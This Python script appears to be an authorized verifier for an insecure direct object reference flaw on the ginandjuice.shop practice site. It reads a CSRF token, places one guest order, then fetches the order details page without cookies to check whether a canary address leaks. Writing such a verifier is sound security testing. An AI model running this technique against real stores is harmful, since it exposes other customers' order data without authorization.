"""IDOR step (1)+(2): place ONE order, then read its id with no cookies.

The cart form carries a single-use csrf token, so the token is read from the
cart page immediately before the post. The order is created in the guest
session that already holds one item; the read afterwards uses a brand-new
opener with no cookie jar at all — that is the whole point: if the details page
answers with the canary address and no session, the id alone is the
authorization.

No second account (step 3) is used or needed here.
"""
from __future__ import annotations

import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from app import mutation  # noqa: E402

UA = "Udjat/1.2 (authorized verifier; one order, then an anonymous read)"
BASE = "https://ginandjuice.shop"
OUT = Path("labs/real-world/gj-r15")
JAR = OUT / "guest-session.jar"
CANARY = "udjat-canary@example.invalid"
CSRF_RX = re.compile(r'name="csrf"[^>]*value="([^"]+)"', re.I)
ORDER_RX = re.compile(r"orderId=([A-Za-z0-9_-]+)")

cart = http.cookiejar.LWPCookieJar(str(JAR))
cart.load(ignore_discard=True, ignore_expires=True)
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cart))


def call(op, method: str, url: str, body: bytes | None = None,
         reason: str = "") -> tuple[int, str, str]:
    if method.upper() not in ("GET", "HEAD"):
        if not mutation.permit(method, url, body, reason):
            raise SystemExit("refused by the mutation gate")
    req = urllib.request.Request(url, data=body, method=method.upper(),
                                 headers={"User-Agent": UA})
    if body is not None:
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with op.open(req, timeout=25) as resp:
            return resp.status, resp.read().decode("utf-8", "replace"), resp.geturl()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace"), url


# Fresh token: single-use, so it is read and spent in the same breath.
status, cart_html, _ = call(opener, "GET", BASE + "/catalog/cart")
match = CSRF_RX.search(cart_html)
if not match:
    raise SystemExit("no csrf token on the cart page")
token = match.group(1)
print(f"cart -> {status}, csrf {token[:6]}…")

body = urllib.parse.urlencode({"csrf": token}).encode()
status, html, final = call(
    opener, "POST", BASE + "/catalog/cart/checkout", body,
    "IDOR step (1): place one order from the guest cart (canary address on the "
    "account if the form asks for one)")
print(f"checkout -> {status} ({len(html)} bytes) final={final}")
(OUT / "step2-checkout.html").write_text(html, encoding="utf-8")

ids = ORDER_RX.findall(html) + ORDER_RX.findall(final)
report = {"checkout_status": status, "final_url": final,
          "order_ids": sorted(set(ids)), "canary": CANARY}
print("order ids found:", report["order_ids"])
(OUT / "step2-checkout.json").write_text(json.dumps(report, indent=2),
                                         encoding="utf-8")

if not ids:
    print("\n-- body text --")
    print(" ".join(re.sub(r"<[^>]+>", " ", html).split())[:600])
    raise SystemExit(0)

order_id = ids[0]
# Step (2): a new opener, no cookies, no session.
anon = urllib.request.build_opener()
url = f"{BASE}/order/details?orderId={order_id}"
status2, details, _ = call(anon, "GET", url)
print(f"anonymous details -> {status2} ({len(details)} bytes)")
(OUT / "step2-anonymous-details.html").write_text(details, encoding="utf-8")

text = " ".join(re.sub(r"<[^>]+>", " ", details).split())
print("\n-- anonymous body text --")
print(text[:800])
print("\ncanary present anonymously:", CANARY in details)
report.update({"order_id": order_id, "anonymous_status": status2,
               "anonymous_len": len(details),
               "canary_present_anonymously": CANARY in details,
               "anonymous_text": text[:800]})
(OUT / "step2-checkout.json").write_text(json.dumps(report, indent=2),
                                         encoding="utf-8")
